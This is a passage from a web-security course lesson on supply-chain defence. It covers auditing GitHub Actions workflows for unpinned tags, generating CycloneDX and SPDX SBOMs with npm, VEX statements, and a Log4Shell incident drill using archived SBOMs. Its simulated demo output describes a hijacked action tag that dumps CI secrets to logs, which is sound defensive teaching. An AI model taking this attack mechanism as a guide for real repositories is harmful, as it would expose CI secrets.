      - run: npm ci --ignore-scripts &amp;&amp; npm test
&#96;;

const dependabotYml = &#96;version: 2
updates:
  - package-ecosystem: "npm"
    directory: "/"
    schedule: { interval: "weekly" }
  - package-ecosystem: "github-actions"
    directory: "/"
    schedule: { interval: "weekly" }
&#96;;

fs.writeFileSync(path.join(wfDir, 'ci-before.yml'), vulnerableWorkflow);
fs.writeFileSync(path.join(wfDir, 'ci-after.yml'), hardenedWorkflow);
fs.writeFileSync(path.join(sandbox, '.github', 'dependabot.yml'), dependabotYml);

const FULL_SHA_RE = /^[0-9a-f]{40}$/i;

function auditWorkflow(filePath) {
  const lines = fs.readFileSync(filePath, 'utf8').split('&#92;n');
  const findings = [];
  for (let i = 0; i &lt; lines.length; i++) {
    const m = lines[i].match(/^&#92;s*-?&#92;s*uses:&#92;s*([^&#92;s#]+)/);
    if (!m) continue;
    const spec = m[1];
    if (spec.startsWith('./')) continue; <span class="tok-comment">// local action in the same repo</span>
    const atIdx = spec.lastIndexOf('@');
    const ref = atIdx &gt;= 0 ? spec.slice(atIdx + 1) : '';
    const pinned = FULL_SHA_RE.test(ref);
    findings.push({ line: i + 1, spec, pinned });
  }
  return findings;
}

console.log('&#92;n=== PHẦN 2: Kiểm toán tệp workflow GitHub Actions ===');
for (const name of ['ci-before.yml', 'ci-after.yml']) {
  const results = auditWorkflow(path.join(wfDir, name));
  const unpinned = results.filter((r) =&gt; !r.pinned);
  console.log(&#96;&#92;nTệp: .github/workflows/&#36;{name} (tổng &#36;{results.length} action, chưa ghim SHA: &#36;{unpinned.length})&#96;);
  for (const r of results) {
    const status = r.pinned ? 'OK (ghim SHA 40 ký tự)' : 'CANH BAO (tag khả biến!)';
    console.log(&#96;  dòng &#36;{r.line}: &#36;{r.spec} -&gt; &#36;{status}&#96;);
  }
}

const depText = fs.readFileSync(path.join(sandbox, '.github', 'dependabot.yml'), 'utf8');
const hasGhaUpdater = /package-ecosystem:&#92;s*["']?github-actions["']?/.test(depText);
console.log(&#96;&#92;nKiểm tra .github/dependabot.yml có cập nhật github-actions: &#36;{hasGhaUpdater ? 'CO (tự giữ SHA luôn mới)' : 'KHONG'}&#96;);

fs.rmSync(sandbox, { recursive: true, force: true });</code></pre>
<div class="out">=== PHẦN 1: Vì sao Git tag @v45 nguy hiểm hơn commit SHA 40 ký tự ===
[Trước tấn công] uses: vendor/changed-files@v45          -&gt; SAFE: liệt kê danh sách tệp thay đổi trong PR
[Trước tấn công] uses: vendor/changed-files@11bd71901bbe... -&gt; SAFE: liệt kê danh sách tệp thay đổi trong PR

[!] Kẻ tấn công chiếm token repo và dời tag v45 -&gt; commit độc hại...
[Sau tấn công]   uses: vendor/changed-files@v45          -&gt; MALICIOUS: đọc bộ nhớ runner, base64-encode bí mật và in ra log CI!
[Sau tấn công]   uses: vendor/changed-files@11bd71901bbe... -&gt; SAFE: liệt kê danh sách tệp thay đổi trong PR

=== PHẦN 2: Kiểm toán tệp workflow GitHub Actions ===

Tệp: .github/workflows/ci-before.yml (tổng 3 action, chưa ghim SHA: 3)
  dòng 7: actions/checkout@v4 -&gt; CANH BAO (tag khả biến!)
  dòng 8: actions/setup-node@v4 -&gt; CANH BAO (tag khả biến!)
  dòng 9: tj-actions/changed-files@v45 -&gt; CANH BAO (tag khả biến!)

Tệp: .github/workflows/ci-after.yml (tổng 2 action, chưa ghim SHA: 0)
  dòng 9: actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683 -&gt; OK (ghim SHA 40 ký tự)
  dòng 10: actions/setup-node@49933ea5288caeca8642d1e84afbd3f7d6820020 -&gt; OK (ghim SHA 40 ký tự)

Kiểm tra .github/dependabot.yml có cập nhật github-actions: CO (tự giữ SHA luôn mới)</div>

<p>Notice one more hardening detail inside <code>ci-after.yml</code>: <code>permissions: contents: read</code>. That restricts the built-in <code>GITHUB_TOKEN</code> to read-only access so even if a step misbehaves, it cannot push commits or overwrite releases. For full GitHub Actions hardening — OIDC cloud authentication, runner egress filtering, and workflow permission templates — continue with Chapter 14 of <a href="/courses/github-actions">GitHub Actions</a> and <a href="/courses/devsecops">DevSecOps: Security in CI/CD</a>.</p>
<div class="callout warn"><p><strong>What a pinned SHA does <em>not</em> protect you from:</strong></p>
<ul>
<li><strong>A malicious SHA is still malicious.</strong> If you pin it, or a bot bumps you onto it, you run it.</li>
<li><strong>Nested dependencies are not locked.</strong> The action may itself call another action by tag, or download a script or binary at run time; your SHA does not freeze either one.</li>
</ul>
<p>So: read the diff of every PR that changes a SHA, keep the <code>cooldown</code> on <code>github-actions</code>, and check that the SHA belongs to the original repository, not to a fork. GitHub can display a fork’s commit under the parent repository’s URL; such a page warns that the commit does not belong to any branch on this repository. Compare the SHA with the release tag, for example with <code>git ls-remote https://github.com/actions/checkout "refs/tags/v4.2.2*"</code>.</p>
<p><strong>The trade-off: no Dependabot alerts for SHA-pinned actions.</strong> Dependabot alerts only cover actions referenced by a semantic version (such as <code>@v4.2.2</code>), not by SHA. <em>Version updates</em> can still move your SHA forward, but that is a routine upgrade, not a vulnerability warning. Compensate by watching the advisories of the actions you use (GitHub Advisory Database) or by running <code>zizmor</code>, whose <code>known-vulnerable-actions</code> audit looks them up (it needs online access and a GitHub token).</p></div>

<h3>4. What is an SBOM? The nutrition label for your software</h3>
<p>Pick up any box of instant noodles or bottled drink at a convenience store and flip it over: you see a standardised <strong>ingredients label</strong>. If food inspectors recall a contaminated preservative batch, supermarkets do not send every product on the shelf to a chemistry lab — they check the label and pull the exact affected items in minutes. A <strong>Software Bill of Materials (SBOM)</strong> is that exact machine-readable ingredients label for a software build: a structured JSON or XML file listing every direct and transitive component, its exact version, its license, its cryptographic hash, and which component depends on which.</p>
<p><strong>Wait — why isn’t <code>package-lock.json</code> already an SBOM?</strong> Great question! <code>package-lock.json</code> is npm-specific, only describes JavaScript dependencies, and uses npm’s internal format. A real production platform runs Node.js APIs, Next.js frontends, Spring Boot services, Python workers, and Linux base packages inside Docker containers. Security scanners and incident-response platforms need <em>one</em> common schema across every language. Two international standards dominate the industry:</p>

<table>
<thead>
<tr>
<th>Feature</th>
<th>CycloneDX</th>
<th>SPDX</th>
</tr>
</thead>
<tbody>
<tr>
<td><strong>Maintainer &amp; standard</strong></td>
<td>OWASP Foundation (standardised as <strong>ECMA-424</strong>).</td>
<td>Linux Foundation (SPDX 2.2.1 is recognised as <strong>ISO/IEC 5962:2021</strong>; 2.3 and 3.0 are later releases, 3.0 adding modular profiles).</td>
</tr>
<tr>
<td><strong>Original sweet spot</strong></td>
<td>Application security (AppSec), dependency graphs, vulnerability tracking, and native <strong>VEX</strong> support.</td>
<td>Open-source license compliance and legal provenance (now expanded to security &amp; AI in SPDX 3.0).</td>
</tr>
<tr>
<td><strong>Ecosystem tooling</strong></td>
<td><code>npm sbom --sbom-format cyclonedx</code>, Spring Boot 3.3+ built-in CycloneDX plugin, OWASP Dependency-Track, Syft, Trivy.</td>
<td><code>npm sbom --sbom-format spdx</code>, GitHub Dependency Graph "Export SBOM", Syft, Trivy.</td>
</tr>
<tr>
<td><strong>Which to pick?</strong></td>
<td>Default choice for AppSec teams and vulnerability management (Node.js + Spring Boot).</td>
<td>Required when enterprise/legal procurement explicitly asks for SPDX (note: ISO/IEC 5962:2021 means version 2.2.1, while <code>npm sbom</code> emits 2.3).</td>
</tr>
</tbody>
</table>

<p>Across both CycloneDX and SPDX, components are uniquely identified using a <strong>Package URL (<code>purl</code>, standardised as ECMA-427)</strong> with the universal format <code>pkg:&lt;type&gt;/&lt;namespace&gt;/&lt;name&gt;@&lt;version&gt;</code>:</p>
<ul>
<li>Unscoped npm package: <code>pkg:npm/express@4.21.2</code></li>
<li>Scoped npm package (<code>@</code> encoded as <code>%40</code>): <code>pkg:npm/%40types/node@22.10.0</code></li>
<li>Maven / Spring Boot artifact: <code>pkg:maven/org.apache.logging.log4j/log4j-core@2.14.1</code></li>
<li>Alpine OS package inside a Docker image: <code>pkg:apk/alpine/openssl@3.3.2-r0</code></li>
</ul>
<p>Because npm v10+ ships a built-in <code>npm sbom</code> command, you do not even need to install a third-party CLI to generate a spec-compliant SBOM for your Node.js projects! Run <strong>Demo 3</strong> to invoke the real <code>npm sbom --package-lock-only</code> command offline on a temporary <code>labflow-api</code> project and inspect both CycloneDX 1.5 (with <code>--omit=dev</code> for production) and SPDX-2.3 (including dev tools). Notice <code>process.platform === 'win32' ? 'npm.cmd' : 'npm'</code>: on Windows, npm is launched via a <code>.cmd</code> wrapper, so checking <code>process.platform</code> keeps the script working cleanly on macOS, Linux, and Windows:</p>

<pre><code class="language-javascript"><span class="tok-comment">// chay/sec-8-3-dependabot/03-generate-sbom.mjs</span>
<span class="tok-comment">// Generates real CycloneDX 1.5 and SPDX-2.3 SBOMs offline via npm sbom --package-lock-only.</span>

import crypto from 'node:crypto';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { execFileSync } from 'node:child_process';

function fakeSri(label) {
  const b64 = crypto.createHash('sha512').update(label).digest('base64');
  return &#96;sha512-&#36;{b64}&#96;;
}

const projectDir = fs.mkdtempSync(path.join(os.tmpdir(), 'sec-8-3-sbom-'));

fs.writeFileSync(
  path.join(projectDir, 'package.json'),
  JSON.stringify(
    {
      name: 'labflow-api',
      version: '1.4.0',
      license: 'MIT',
      dependencies: {
        express: '^4.21.2',
        'mini-merge': '1.2.1',
      },
      devDependencies: {
        eslint: '^9.15.0',
      },
    },
    null,
    2
  )
);

fs.writeFileSync(
  path.join(projectDir, 'package-lock.json'),
  JSON.stringify(
    {
      name: 'labflow-api',
      version: '1.4.0',
      lockfileVersion: 3,
      requires: true,
      packages: {
        '': {
          name: 'labflow-api',
          version: '1.4.0',
          license: 'MIT',
          dependencies: { express: '^4.21.2', 'mini-merge': '1.2.1' },
          devDependencies: { eslint: '^9.15.0' },
        },
        'node_modules/express': {
          version: '4.21.2',
          resolved: 'https://registry.npmjs.org/express/-/express-4.21.2.tgz',
          integrity: fakeSri('express-4.21.2-demo-tarball'),
          license: 'MIT',
          dependencies: { 'body-parser': '1.20.3', qs: '6.13.0' },
        },
        'node_modules/body-parser': {
          version: '1.20.3',
          resolved: 'https://registry.npmjs.org/body-parser/-/body-parser-1.20.3.tgz',
          integrity: fakeSri('body-parser-1.20.3-demo-tarball'),
          license: 'MIT',
        },
        'node_modules/qs': {
          version: '6.13.0',
          resolved: 'https://registry.npmjs.org/qs/-/qs-6.13.0.tgz',
          integrity: fakeSri('qs-6.13.0-demo-tarball'),
          license: 'BSD-3-Clause',
        },
        'node_modules/mini-merge': {
          version: '1.2.1',
          resolved: 'https://registry.npmjs.org/mini-merge/-/mini-merge-1.2.1.tgz',
          integrity: fakeSri('mini-merge-1.2.1-demo-tarball'),
          license: 'MIT',
        },
        'node_modules/eslint': {
          version: '9.15.0',
          dev: true,
          resolved: 'https://registry.npmjs.org/eslint/-/eslint-9.15.0.tgz',
          integrity: fakeSri('eslint-9.15.0-demo-tarball'),
          license: 'MIT',
        },
      },
    },
    null,
    2
  )
);

const npmBin = process.platform === 'win32' ? 'npm.cmd' : 'npm';
const execOpts = { cwd: projectDir, encoding: 'utf8', shell: process.platform === 'win32' };

<span class="tok-comment">// 1. Generate production-only CycloneDX SBOM (--omit=dev)</span>
const cdxRaw = execFileSync(
  npmBin,
  ['sbom', '--package-lock-only', '--sbom-format', 'cyclonedx', '--sbom-type', 'application', '--omit=dev'],
  execOpts
);
const cdx = JSON.parse(cdxRaw);

console.log('=== SBOM CycloneDX (chỉ production: --omit=dev) ===');
console.log(&#96;Định dạng: &#36;{cdx.bomFormat} &#36;{cdx.specVersion} | Công cụ sinh: &#36;{cdx.metadata.tools[0].vendor} &#36;{cdx.metadata.tools[0].name}&#96;);
console.log(&#96;Gốc dự án: &#36;{cdx.metadata.component.purl}&#96;);
console.log(&#96;Số thành phần production: &#36;{cdx.components.length} (eslint thuộc devDependencies đã bị loại bỏ)&#96;);
for (const c of cdx.components) {
  const hash = c.hashes?.[0];
  const lic = c.licenses?.[0]?.license?.id || 'UNKNOWN';
  console.log(&#96;  - &#36;{c.purl} | license=&#36;{lic} | &#36;{hash.alg}=&#36;{hash.content.slice(0, 16)}...&#96;);
}
console.log('&#92;nCây phụ thuộc (dependencies graph trong CycloneDX):');
for (const d of cdx.dependencies) {
  if (d.dependsOn.length &gt; 0) {
    console.log(&#96;  &#36;{d.ref} -&gt; [&#36;{d.dependsOn.join(', ')}]&#96;);
  }
}

<span class="tok-comment">// 2. Generate SPDX SBOM (including devDependencies for comparison)</span>
const spdxRaw = execFileSync(
  npmBin,
  ['sbom', '--package-lock-only', '--sbom-format', 'spdx'],
  execOpts
);
const spdx = JSON.parse(spdxRaw);
const hasEslintInSpdx = spdx.packages.some((p) =&gt; p.name === 'eslint');
console.log('&#92;n=== So sánh với SBOM SPDX (đủ cả devDependencies) ===');
console.log(&#96;Định dạng: &#36;{spdx.spdxVersion} | Tổng packages (gồm cả gốc + dev): &#36;{spdx.packages.length} | Có eslint: &#36;{hasEslintInSpdx}&#96;);

fs.rmSync(projectDir, { recursive: true, force: true });</code></pre>
<div class="out">=== SBOM CycloneDX (chỉ production: --omit=dev) ===
Định dạng: CycloneDX 1.5 | Công cụ sinh: npm cli
Gốc dự án: pkg:npm/labflow-api@1.4.0
Số thành phần production: 4 (eslint thuộc devDependencies đã bị loại bỏ)
  - pkg:npm/body-parser@1.20.3 | license=MIT | SHA-512=87c1e317ec3ec6c4...
  - pkg:npm/express@4.21.2 | license=MIT | SHA-512=c39c45738e452441...
  - pkg:npm/mini-merge@1.2.1 | license=MIT | SHA-512=47bac2e082d9835d...
  - pkg:npm/qs@6.13.0 | license=BSD-3-Clause | SHA-512=1b90b5a16c612ee0...

Cây phụ thuộc (dependencies graph trong CycloneDX):
  labflow-api@1.4.0 -&gt; [express@4.21.2, mini-merge@1.2.1]
  express@4.21.2 -&gt; [body-parser@1.20.3, qs@6.13.0]

=== So sánh với SBOM SPDX (đủ cả devDependencies) ===
Định dạng: SPDX-2.3 | Tổng packages (gồm cả gốc + dev): 6 | Có eslint: true</div>

<p>Look closely at what <code>npm sbom</code> produced automatically from the lockfile alone: it converted npm’s base64 SRI hashes into hex <code>SHA-512</code> entries, preserved each package’s <code>license</code> (helpful for spotting restrictive licenses like AGPL before shipping!), omitted <code>eslint</code> when <code>--omit=dev</code> was passed, and recorded the exact transitive graph (<code>express@4.21.2 -&gt; [body-parser@1.20.3, qs@6.13.0]</code>).</p>

<h3>5. Using SBOM and VEX in a real 0-day incident (and in Spring Boot)</h3>
<p>Generating an SBOM and letting it sit unused in a forgotten build log helps nobody. Its real superpower appears when you <strong>archive every release’s SBOM in a central catalog</strong> (such as <strong>OWASP Dependency-Track</strong>) and pair it with <strong>VEX (Vulnerability Exploitability eXchange)</strong>.</p>
<p>Why do you need VEX alongside an SBOM? Remember <em>reachability</em> from <a href="/courses/web-security/learn?lessonSlug=sec-8-1-npm-audit">Lesson 8.1</a>: an SBOM answers <em>"Is component X inside this service?"</em> — a yes/no inventory fact. A <strong>VEX statement</strong> answers <em>"Is this service actually exploitable via CVE-Y?"</em>. Without VEX, scanners raise the same false alarm on every build even after your team proved the vulnerable function never runs.</p>
<p>There are several VEX formats and <strong>their words are not interchangeable</strong>:</p>
<table>
<thead><tr><th>Meaning</th><th>OpenVEX (<code>status</code>) / CSAF</th><th>CycloneDX (<code>analysis.state</code>)</th></tr></thead>
<tbody>
<tr><td>Still being checked</td><td><code>under_investigation</code></td><td><code>in_triage</code></td></tr>
<tr><td>Exploitable, must act</td><td><code>affected</code> (CSAF: <code>known_affected</code>)</td><td><code>exploitable</code></td></tr>
<tr><td>Not exploitable</td><td><code>not_affected</code> (CSAF: <code>known_not_affected</code>)</td><td><code>not_affected</code> or <code>false_positive</code></td></tr>
<tr><td>Fixed</td><td><code>fixed</code></td><td><code>resolved</code></td></tr>
<tr><td>Reason "the vulnerable code never runs"</td><td><code>vulnerable_code_not_in_execute_path</code></td><td><code>code_not_reachable</code></td></tr>
</tbody>
</table>
<p>This lesson uses the <strong>OpenVEX words</strong>. The <code>vex-catalog.json</code> file in Demo 4 is a <strong>simplified teaching format</strong>, not a valid OpenVEX, CSAF, or CycloneDX document: it matches only on <code>service</code> + <code>purl</code>, while a real statement is also tied to a specific vulnerability — a "not affected" for one CVE must never silence another.</p>

<div class="lz-map">
<div class="lz-node"><span class="lz-badge">1</span><div class="lz-nbody"><div class="lz-ntitle">Generate at build time in CI</div><div class="lz-nsub">Run <code>npm sbom</code>, CycloneDX Maven plugin, or <code>syft</code> on every release tag so the SBOM matches the exact shipped artifact.</div></div></div>
<div class="lz-node"><span class="lz-badge">2</span><div class="lz-nbody"><div class="lz-ntitle">Store in an internal SBOM catalog</div><div class="lz-nsub">Upload <code>*.cdx.json</code> to Dependency-Track or internal release storage — never expose it on a public web path.</div></div></div>
<div class="lz-node"><span class="lz-badge">3</span><div class="lz-nbody"><div class="lz-ntitle">Continuous advisory matching</div><div class="lz-nsub">When a new CVE drops on Friday night, query every service’s PURLs in milliseconds without touching production servers.</div></div></div>
<div class="lz-node"><span class="lz-badge">4</span><div class="lz-nbody"><div class="lz-ntitle">Triage &amp; attach VEX decisions</div><div class="lz-nsub">Patch <code>affected</code> services immediately; record <code>not_affected</code> VEX justifications where reachability checks prove safety.</div></div></div>
</div>

<p>Let us run <strong>Demo 4</strong> — a realistic Friday-night 0-day drill across three services (a Node.js API, a Next.js web app, and a Spring Boot billing service). Notice the helper <code>findDependencyPath</code>: it runs a simple <strong>BFS (Breadth-First Search)</strong> queue over the CycloneDX <code>dependencies</code> graph starting from the root app so incident responders immediately see <em>which</em> direct library pulled in the vulnerable transitive package:</p>
<pre><code class="language-javascript"><span class="tok-comment">// chay/sec-8-3-dependabot/04-sbom-incident-query.mjs</span>
<span class="tok-comment">// Friday-night 0-day incident drill: queries archived CycloneDX SBOMs + VEX catalog in milliseconds.</span>

import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';

const archiveDir = fs.mkdtempSync(path.join(os.tmpdir(), 'sec-8-3-archive-'));

const artifacts = [
  {
    file: 'labflow-api.cdx.json',
    sbom: {
      bomFormat: 'CycloneDX',
      specVersion: '1.5',
      metadata: {
        component: { 'bom-ref': 'labflow-api@1.4.0', name: 'labflow-api (Node.js)', purl: 'pkg:npm/labflow-api@1.4.0' },
      },
      components: [
        { 'bom-ref': 'express@4.21.2', purl: 'pkg:npm/express@4.21.2' },
        { 'bom-ref': 'report-kit@2.0.0', purl: 'pkg:npm/report-kit@2.0.0' },
        { 'bom-ref': 'mini-merge@1.2.0', purl: 'pkg:npm/mini-merge@1.2.0' },
      ],
      dependencies: [
        { ref: 'labflow-api@1.4.0', dependsOn: ['express@4.21.2', 'report-kit@2.0.0'] },
        { ref: 'report-kit@2.0.0', dependsOn: ['mini-merge@1.2.0'] },
      ],
    },
  },
  {
    file: 'labflow-web.cdx.json',
    sbom: {
      bomFormat: 'CycloneDX',
      specVersion: '1.5',
      metadata: {
        component: { 'bom-ref': 'labflow-web@2.1.0', name: 'labflow-web (Next.js)', purl: 'pkg:npm/labflow-web@2.1.0' },
      },
      components: [
        { 'bom-ref': 'next@15.1.0', purl: 'pkg:npm/next@15.1.0' },
        { 'bom-ref': 'mini-merge@1.2.0', purl: 'pkg:npm/mini-merge@1.2.0' },
      ],
      dependencies: [
        { ref: 'labflow-web@2.1.0', dependsOn: ['next@15.1.0', 'mini-merge@1.2.0'] },
      ],
    },
  },
  {
    file: 'billing-service.cdx.json',
    sbom: {
      bomFormat: 'CycloneDX',
      specVersion: '1.5',
      metadata: {
        component: { 'bom-ref': 'billing-service@3.2.0', name: 'billing-service (Spring Boot)', purl: 'pkg:maven/com.example/billing-service@3.2.0' },
      },
      components: [
        { 'bom-ref': 'spring-boot-starter-web@3.3.5', purl: 'pkg:maven/org.springframework.boot/spring-boot-starter-web@3.3.5' },
        { 'bom-ref': 'legacy-pdf-exporter@1.0.2', purl: 'pkg:maven/com.example/legacy-pdf-exporter@1.0.2' },
        { 'bom-ref': 'log4j-core@2.14.1', purl: 'pkg:maven/org.apache.logging.log4j/log4j-core@2.14.1' },
      ],
      dependencies: [
        { ref: 'billing-service@3.2.0', dependsOn: ['spring-boot-starter-web@3.3.5', 'legacy-pdf-exporter@1.0.2'] },
        { ref: 'legacy-pdf-exporter@1.0.2', dependsOn: ['log4j-core@2.14.1'] },
      ],
    },
  },
];

<span class="tok-comment">// Simplified teaching format using OpenVEX words; not a valid OpenVEX / CSAF / CycloneDX file.</span>
const vexStatements = [
  {
    service: 'labflow-web (Next.js)',
    purl: 'pkg:npm/mini-merge@1.2.0',
    advisory: 'CVE-DEMO-2026-0001',
    state: 'not_affected',
    justification: 'vulnerable_code_not_in_execute_path',
    detail: 'Chỉ dùng ở script build tĩnh nội bộ, không nhận JSON từ người dùng.',
  },
];

for (const a of artifacts) {
  fs.writeFileSync(path.join(archiveDir, a.file), JSON.stringify(a.sbom, null, 2));
}
fs.writeFileSync(path.join(archiveDir, 'vex-catalog.json'), JSON.stringify(vexStatements, null, 2));

<span class="tok-comment">// Find the shortest dependency chain from app root to target component via BFS</span>
function findDependencyPath(sbom, targetRef) {
  const root = sbom.metadata.component['bom-ref'];
  const adj = new Map(sbom.dependencies.map((d) =&gt; [d.ref, d.dependsOn]));
  const queue = [[root]];
  const visited = new Set([root]);
  while (queue.length &gt; 0) {
    const cur = queue.shift();
    const last = cur[cur.length - 1];
    if (last === targetRef) return cur;
    for (const next of adj.get(last) || []) {
      if (!visited.has(next)) {
        visited.add(next);
        queue.push([...cur, next]);
      }
    }
  }
  return [root, '...', targetRef];
}

function querySbomArchive(dir, targetPurl) {
  const files = fs.readdirSync(dir).filter((f) =&gt; f.endsWith('.cdx.json')).sort();
  const vexList = JSON.parse(fs.readFileSync(path.join(dir, 'vex-catalog.json'), 'utf8'));
  const hits = [];

  for (const file of files) {
    const sbom = JSON.parse(fs.readFileSync(path.join(dir, file), 'utf8'));
    <span class="tok-comment">// Teaching shortcut: exact version only. Real advisories need name + version RANGE.</span>
    const comp = sbom.components.find((c) =&gt; c.purl === targetPurl);
    if (!comp) continue;
    const serviceName = sbom.metadata.component.name;
    const depPath = findDependencyPath(sbom, comp['bom-ref']);
    const vex = vexList.find((v) =&gt; v.service === serviceName &amp;&amp; v.purl === targetPurl);
    hits.push({
      file,
      service: serviceName,
      path: depPath.join(' -&gt; '),
      vexStatus: vex ? &#96;&#36;{vex.state} (&#36;{vex.justification})&#96; : 'affected (CHUA CO VEX MIEN NHIEM — CAN VA NGAY)',
      note: vex ? vex.detail : 'Gói tồn tại trong SBOM production và chưa có bằng chứng không khai thác được.',
    });
  }
  return { totalFiles: files.length, hits };
}

const alerts = [
  { label: 'Sự cố 1 (npm bắc cầu)', purl: 'pkg:npm/mini-merge@1.2.0' },
  { label: 'Sự cố 2 (Log4Shell — CVE-2021-44228)', purl: 'pkg:maven/org.apache.logging.log4j/log4j-core@2.14.1' },
];

for (const alert of alerts) {
  const res = querySbomArchive(archiveDir, alert.purl);
  console.log(&#96;&#92;n=== TRA CỨU KHẨN: &#36;{alert.label} ===&#96;);
  console.log(&#96;PURL cần tìm: &#36;{alert.purl} (quét &#36;{res.totalFiles} tệp SBOM, khớp: &#36;{res.hits.length})&#96;);
  for (const h of res.hits) {
    console.log(&#96;  * Dịch vụ : &#36;{h.service} [&#36;{h.file}]&#96;);
    console.log(&#96;    Đường đi: &#36;{h.path}&#96;);
    console.log(&#96;    VEX     : &#36;{h.vexStatus}&#96;);
    console.log(&#96;    Ghi chú : &#36;{h.note}&#96;);
  }
}

fs.rmSync(archiveDir, { recursive: true, force: true });</code></pre>
<div class="out">=== TRA CỨU KHẨN: Sự cố 1 (npm bắc cầu) ===
PURL cần tìm: pkg:npm/mini-merge@1.2.0 (quét 3 tệp SBOM, khớp: 2)
  * Dịch vụ : labflow-api (Node.js) [labflow-api.cdx.json]
    Đường đi: labflow-api@1.4.0 -&gt; report-kit@2.0.0 -&gt; mini-merge@1.2.0
    VEX     : affected (CHUA CO VEX MIEN NHIEM — CAN VA NGAY)
    Ghi chú : Gói tồn tại trong SBOM production và chưa có bằng chứng không khai thác được.
  * Dịch vụ : labflow-web (Next.js) [labflow-web.cdx.json]
    Đường đi: labflow-web@2.1.0 -&gt; mini-merge@1.2.0
    VEX     : not_affected (vulnerable_code_not_in_execute_path)
    Ghi chú : Chỉ dùng ở script build tĩnh nội bộ, không nhận JSON từ người dùng.

=== TRA CỨU KHẨN: Sự cố 2 (Log4Shell — CVE-2021-44228) ===
PURL cần tìm: pkg:maven/org.apache.logging.log4j/log4j-core@2.14.1 (quét 3 tệp SBOM, khớp: 1)
  * Dịch vụ : billing-service (Spring Boot) [billing-service.cdx.json]
    Đường đi: billing-service@3.2.0 -&gt; legacy-pdf-exporter@1.0.2 -&gt; log4j-core@2.14.1
    VEX     : affected (CHUA CO VEX MIEN NHIEM — CAN VA NGAY)
    Ghi chú : Gói tồn tại trong SBOM production và chưa có bằng chứng không khai thác được.</div>

<div class="callout danger"><p><strong>Do not copy Demo 4’s exact-string match into a real incident.</strong> It finds only one version. A real advisory covers a <em>range</em>: Log4Shell (<code>CVE-2021-44228</code>) affects <code>log4j-core</code> from <code>2.0-beta9</code> up to, but not including, <code>2.15.0</code>, except the backported fixes (<code>2.12.2</code> and later 2.12.x, <code>2.3.1</code> and later 2.3.x). Searching for <code>2.14.1</code> alone silently misses services on <code>2.13.3</code> or <code>2.14.0</code>.</p>
<table>
<thead><tr><th><code>log4j-core</code> in the SBOM</th><th>Exact search for 2.14.1</th><th>Affected by CVE-2021-44228?</th></tr></thead>
<tbody>
<tr><td>2.14.1</td><td>Found</td><td>Yes</td></tr>
<tr><td>2.14.0</td><td>Missed</td><td>Yes</td></tr>
<tr><td>2.13.3</td><td>Missed</td><td>Yes</td></tr>
<tr><td>2.12.2</td><td>Missed</td><td>No (backport)</td></tr>
</tbody>
</table>
<p>Match by <strong>package name and version range</strong> with a tool that understands advisories: Dependency-Track, Grype (<code>grype sbom:./app.cdx.json</code>), or <code>osv-scanner</code>. And "outside this CVE’s range" is not "done": 2.15.0 was an incomplete fix, so upgrade to the latest release (at least 2.17.1 on the main line).</p></div>

<p><strong>On the Spring Boot / Java side:</strong> starting with <strong>Spring Boot 3.3</strong>, SBOM generation is built straight into the framework (see also <a href="/courses/spring-boot">Spring Boot</a>). Because <code>spring-boot-starter-parent</code> already manages the version and execution of <code>cyclonedx-maven-plugin</code>, you simply declare the plugin in <code>pom.xml</code> and run <code>mvn package</code> — Spring Boot automatically generates <code>META-INF/sbom/application.cdx.json</code> inside your executable JAR! And for automated updates, both Dependabot (<code>package-ecosystem: "maven"</code> or <code>"gradle"</code>) and Renovate understand <code>pom.xml</code> and <code>build.gradle</code> natively (illustrative snippet — not executed in this lesson; serves the same role as Demo 3 above):</p>
<pre><code class="language-html"><span class="tok-comment">&lt;!-- pom.xml (Spring Boot 3.3+) — illustrative snippet, not executed in this lesson --&gt;</span>
&lt;build&gt;
  &lt;plugins&gt;
    &lt;plugin&gt;
      &lt;groupId&gt;org.cyclonedx&lt;/groupId&gt;
      &lt;artifactId&gt;cyclonedx-maven-plugin&lt;/artifactId&gt;
    &lt;/plugin&gt;
  &lt;/plugins&gt;
&lt;/build&gt;</code></pre>

<div class="pitfall co-tieu-de"><p><strong>Trap — exposing <code>/actuator/sbom</code> or placing <code>sbom.json</code> inside a public web folder.</strong> Spring Boot Actuator offers a convenient <code>/actuator/sbom</code> endpoint, and some teams accidentally expose it on the public internet alongside their REST API. Doing so hands every attacker a live, accurate blueprint of every library and exact version running on your server — making weaponisation trivial the moment a new CVE drops. Keep SBOMs in internal CI artifacts, Dependency-Track, or an internal-only management port locked behind authentication, and share them with enterprise customers privately when requested.</p></div>

<h3>6. Detecting gaps, common half-fixes, and advanced variants</h3>
<p><strong>How to detect missing supply-chain hygiene in your own repos:</strong> besides running Demo 2’s audit script locally, real teams combine lightweight static checks in CI: <strong><code>zizmor</code></strong> (a security audit for workflows: unpinned actions, overly broad <code>GITHUB_TOKEN</code> permissions, template injection, known-vulnerable actions), <strong><code>actionlint</code></strong> (a correctness linter: workflow syntax, expressions, shellcheck on <code>run:</code> blocks, and some script injection cases; it does <em>not</em> check SHA pinning or broad permissions), <strong>OpenSSF Scorecard</strong> (scores repos automatically on Dependency-Update-Tool, Pinned-Dependencies, Token-Permissions, and Vulnerabilities), and <strong><code>syft</code> / <code>trivy sbom</code></strong> to inspect what is actually inside built Docker images.</p>

<table>
<thead>
<tr>
<th>What many developers think is enough (Half-fix)</th>
<th>Why it still fails</th>
<th>The right practice</th>
</tr>
</thead>
<tbody>
<tr>
<td>Turn on Dependabot <strong>alerts</strong> only and never configure updates.</td>
<td>Alerts sit unread for months; no PRs are opened, so nothing gets tested or patched.</td>
<td>Enable <strong>security updates</strong> + scheduled <strong>version updates</strong> with <code>groups</code>, <code>cooldown</code>, and clear team SLAs.</td>
</tr>
<tr>
<td>Enable <code>automerge: true</code> for every update with <code>cooldown: 0</code>.</td>
<td>Freshly hijacked releases (like <code>ua-parser-js</code> or <code>chalk</code>/<code>debug</code>) can be merged within hours before takedown.</td>
<td>Enforce 7–14 day <code>cooldown</code> / <code>minimumReleaseAge</code> for automerged updates, require passing CI with <code>npm ci --ignore-scripts</code>, and keep major bumps human-reviewed.</td>
</tr>
<tr>
<td>Pin GitHub Actions with a major tag like <code>@v4</code> or <code>@v45</code>.</td>
<td>Git tags are mutable pointers — an attacker with repo access can move <code>@v45</code> to malware (<code>CVE-2025-30066</code>).</td>
